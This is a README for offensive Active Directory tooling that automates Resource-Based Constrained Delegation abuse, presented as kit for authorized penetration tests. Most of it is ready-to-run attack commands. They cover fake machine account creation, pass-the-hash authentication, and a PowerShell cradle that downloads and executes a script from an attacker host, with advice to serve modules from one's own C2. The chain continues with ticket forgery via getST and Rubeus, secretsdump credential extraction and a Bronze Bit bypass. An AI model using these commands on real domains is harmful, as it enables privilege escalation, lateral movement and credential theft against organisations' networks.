# RBCD Abuse Setup Scripts

Tools for automating the setup phase of **Resource-Based Constrained Delegation (RBCD)** abuse during authorized Active Directory penetration tests and red team engagements.

> **Legal Notice:** These tools are intended for use only on systems you own or have explicit written authorization to test. Unauthorized use against production environments is illegal.

---

## What is RBCD Abuse?

Resource-Based Constrained Delegation is a Kerberos delegation mechanism introduced in Windows Server 2012. When an attacker controls an account with `GenericWrite` or `WriteProperty` over a computer object, they can write a controlled account's SID into the target's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute. This allows the controlled account to impersonate any user to the target via `S4U2Self` + `S4U2Proxy`, resulting in a service ticket usable for lateral movement.

**Reference:** https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd

---

## Scripts Overview

| Script | Platform | Auth Method | Use Case |
|---|---|---|---|
| `rbcd_setup.py` | Linux / macOS | Explicit credentials / hashes | Attacker box with network access to DC |
| `Invoke-RBCDSetup.ps1` | Windows | Current user context | Foothold / reverse shell on domain-joined host |

---

---

## `rbcd_setup.py` — Python / Impacket

### Requirements

```bash
pip install impacket ldap3
```

Python 3.8+ recommended.

### How It Works

Connects directly to the Domain Controller over LDAP/LDAPS from the attacker machine using explicit credentials or NTLM hashes. Uses `ldap3` for all directory operations and builds the raw security descriptor in pure Python.

1. Optionally creates a new computer account via SAMR (with LDAP fallback)
2. Resolves the SID of the controlled account
3. Builds a raw security descriptor containing an Allow ACE for that SID
4. Writes the binary SD into `msDS-AllowedToActOnBehalfOfOtherIdentity` on the target

### Usage

```
python3 rbcd_setup.py [-h]
  -d DOMAIN
  -u USERNAME
  (-p PASSWORD | -H HASHES)
  --dc-ip DC_IP
  --target-computer TARGET
  [--new-computer NAME --new-password PASS]
  [--delegate-from SAM]
  [--read-only]
  [--clear]
  [--ldaps]
```

### Examples

```bash
# Full flow — create a new fake computer and configure RBCD on target
python3 rbcd_setup.py \
  -d lab.local -u jdoe -p 'P@ssw0rd' \
  --dc-ip 192.168.1.10 \
  --target-computer WS01 \
  --new-computer FAKEMACHINE \
  --new-password 'Fake1234!'

# Use an existing controlled account (MAQ = 0 or already have a machine account)
python3 rbcd_setup.py \
  -d lab.local -u jdoe -p 'P@ssw0rd' \
  --dc-ip 192.168.1.10 \
  --target-computer WS01 \
  --delegate-from 'EXISTINGCOMP$'

# Pass-the-hash (no plaintext required)
python3 rbcd_setup.py \
  -d lab.local -u jdoe -H ':aad3b435b51404eeaad3b435b51404ee' \
  --dc-ip 192.168.1.10 \
  --target-computer WS01 \
  --new-computer FAKEMACHINE \
  --new-password 'Fake1234!'

# Use LDAPS (port 636) — required on some hardened DCs
python3 rbcd_setup.py \
  -d lab.local -u jdoe -p 'P@ssw0rd' \
  --dc-ip 192.168.1.10 \
  --target-computer WS01 \
  --new-computer FAKEMACHINE \
  --new-password 'Fake1234!' \
  --ldaps

# Read the current delegation attribute
python3 rbcd_setup.py \
  -d lab.local -u jdoe -p 'P@ssw0rd' \
  --dc-ip 192.168.1.10 \
  --target-computer WS01 \
  --read-only

# Clear the attribute (cleanup after engagement)
python3 rbcd_setup.py \
  -d lab.local -u jdoe -p 'P@ssw0rd' \
  --dc-ip 192.168.1.10 \
  --target-computer WS01 \
  --clear

# Verbose / debug output
python3 rbcd_setup.py ... -v
```

### Parameters

| Parameter | Description |
|---|---|
| `-d / --domain` | Domain FQDN (e.g. `lab.local`) |
| `-u / --username` | User with GenericWrite on the target computer object |
| `-p / --password` | Plaintext password |
| `-H / --hashes` | NTLM hashes in `LM:NT` or `:NT` format |
| `--dc-ip` | IP address of the domain controller |
| `--target-computer` | sAMAccountName of the computer to configure (trailing `$` optional) |
| `--new-computer` | Name for the new fake computer account to create |
| `--new-password` | Password for the new computer account |
| `--delegate-from` | sAMAccountName of an existing controlled account |
| `--read-only` | Read and display the current attribute value |
| `--clear` | Remove the attribute (cleanup) |
| `--ldaps` | Use LDAPS on port 636 |
| `-v / --verbose` | Debug output |

### Notes

- Computer creation uses SAMR by default (does not require LDAPS). Falls back to a direct LDAP `add` if SAMR fails.
- Authentication uses NTLM. Kerberos auth is not currently implemented — use `--ldaps` on networks that block NTLMv2 on port 389.
- On success, the script prints ready-to-run `getST.py` and `secretsdump.py` commands for the next phase.

---

---

## `Invoke-RBCDSetup.ps1` — PowerShell (Local / Post-Exploitation)

### Requirements

- **PowerMad** — for `New-MachineAccount` (computer account creation)
- **PowerView** — for `Get-DomainComputer` / `Set-DomainObject` (LDAP operations via current user context)

The script **auto-downloads both modules** on first run. You can redirect the download URLs to your own C2 or web server to avoid hitting GitHub.

No RSAT. No ActiveDirectory module. No explicit credentials needed — runs as the compromised user.

### How It Works

Designed to be dropped or loaded in-memory on a domain-joined host where you already have a shell. All domain operations use the current Windows security context, so no credentials need to be passed or stored in the script.

1. Checks for PowerMad and PowerView — downloads if missing
2. Runs pre-flight checks (domain membership, `MachineAccountQuota`)
3. Creates a fake computer account via `New-MachineAccount` (PowerMad)
4. Resolves the controlled account's SID via `Get-DomainComputer` (PowerView)
5. Builds the raw SD from an SDDL string using native .NET `RawSecurityDescriptor`
6. Writes the attribute via `Set-DomainObject` (PowerView)
7. Prints Impacket and Rubeus follow-up commands with values filled in

### Deployment Options

```powershell
# Option A — fully in-memory, nothing written to disk
IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.99/Invoke-RBCDSetup.ps1')
Invoke-RBCDSetup -TargetComputer WS01

# Option B — run from disk
.\Invoke-RBCDSetup.ps1 -TargetComputer WS01 -NewComputer FAKEMACHINE -NewComputerPassword 'Fake1234!'

# Option C — redirect module downloads to your own server (avoids GitHub)
.\Invoke-RBCDSetup.ps1 -TargetComputer WS01 `
    -PowerMadUrl  'http://192.168.1.99/Powermad.ps1' `
    -PowerViewUrl 'http://192.168.1.99/PowerView.ps1'

# Option D — modules already loaded in session (prior stage / cradle)
.\Invoke-RBCDSetup.ps1 -TargetComputer WS01 -SkipDownload
```

### Examples

```powershell
# Full flow — auto-generate computer name and password
.\Invoke-RBCDSetup.ps1 -TargetComputer WS01

# Specify computer name and password
.\Invoke-RBCDSetup.ps1 -TargetComputer WS01 `
    -NewComputer FAKEMACHINE `
    -NewComputerPassword 'Fake1234!'

# Use an existing controlled account (MAQ = 0 scenario)
.\Invoke-RBCDSetup.ps1 -TargetComputer WS01 -DelegateFrom 'EXISTINGCOMP$'

# Read current delegation attribute
.\Invoke-RBCDSetup.ps1 -TargetComputer WS01 -ReadOnly

# Cleanup
.\Invoke-RBCDSetup.ps1 -TargetComputer WS01 -Clear
```

### Parameters

| Parameter | Description |
|---|---|
| `-TargetComputer` | sAMAccountName of the computer to configure (trailing `$` optional) |
| `-NewComputer` | Name for the new fake computer account (default: `SVC-XXXXX` random) |
| `-NewComputerPassword` | Password for the new account (default: auto-generated 18-char) |
| `-DelegateFrom` | Use an existing account instead of creating one |
| `-ReadOnly` | Read and display the current attribute |
| `-Clear` | Clear the attribute (cleanup) |
| `-ModulePath` | Where to save downloaded modules (default: `$env:TEMP`) |
| `-PowerMadUrl` | Override URL for PowerMad download |
| `-PowerViewUrl` | Override URL for PowerView download |
| `-SkipDownload` | Skip download — use already-loaded modules |

### Pre-flight Checks

On every run the script verifies:

- **Domain membership** — aborts if the host is not domain-joined
- **MachineAccountQuota** — warns if `ms-DS-MachineAccountQuota` is 0 (computer creation will fail; use `-DelegateFrom` instead)
- **Current user context** — prints who the shell is running as

### Notes

- If `-NewComputer` and `-NewComputerPassword` are omitted, both are auto-generated. The values are printed in the next-steps banner — copy them before the session ends.
- Module files are cached in `$env:TEMP` after first download. Subsequent runs use the cached copy unless you delete them.
- `Set-DomainObject` requires the current user to have `GenericWrite` or `WriteProperty` on the target object's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute.

---

## Next Steps (Post-Setup)

After either script completes, finish the attack chain:

### Impacket (Linux)

```bash
# Get a delegated service ticket
getST.py -spn 'cifs/TARGET.lab.local' \
         -impersonate Administrator \
         -dc-ip <DC_IP> \
         'lab.local/FAKEMACHINE:Fake1234!'

# Use the ticket
export KRB5CCNAME=Administrator@cifs_TARGET.lab.local@LAB.LOCAL.ccache
secretsdump.py -k -no-pass lab.local/Administrator@TARGET.lab.local
```

### Rubeus (Windows)

```powershell
# Get NTLM hash of the fake computer password
Rubeus.exe hash /password:Fake1234! /user:FAKEMACHINE /domain:lab.local

# S4U2Self + S4U2Proxy — inject ticket into current session
Rubeus.exe s4u /user:FAKEMACHINE /rc4:<NTLM_HASH> `
    /impersonateuser:Administrator `
    /msdsspn:cifs/TARGET.lab.local `
    /dc:<DC_HOSTNAME> /ptt

# Access the target
ls \\TARGET.lab.local\c$
```

### Bronze Bit bypass (if delegation is blocked)

```bash
# Add -force-forwardable if the target user is Protected Users or marked sensitive
getST.py -spn 'cifs/TARGET.lab.local' \
         -impersonate Administrator \
         -force-forwardable \
         -dc-ip <DC_IP> \
         'lab.local/FAKEMACHINE:Fake1234!'
```

---

## Cleanup

Always remove artifacts after testing:

```bash
# Python
python3 rbcd_setup.py -d lab.local -u jdoe -p 'P@ssw0rd' \
    --dc-ip 192.168.1.10 --target-computer WS01 --clear
```

```powershell
# PowerShell
.\Invoke-RBCDSetup.ps1 -TargetComputer WS01 -Clear
```

Then delete the fake computer account:

```bash
# Impacket
addcomputer.py -computer-name 'FAKEMACHINE$' -computer-pass 'Fake1234!' \
    -dc-ip 192.168.1.10 -delete 'lab.local/jdoe:P@ssw0rd'
```

```powershell
# PowerView
Get-DomainComputer FAKEMACHINE | Remove-DomainObject
```

---

## References

- https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd
- https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html
- https://blog.stealthbits.com/resource-based-constrained-delegation-abuse/
- https://github.com/Kevin-Robertson/Powermad
- https://github.com/PowerShellMafia/PowerSploit
- https://github.com/fortra/impacket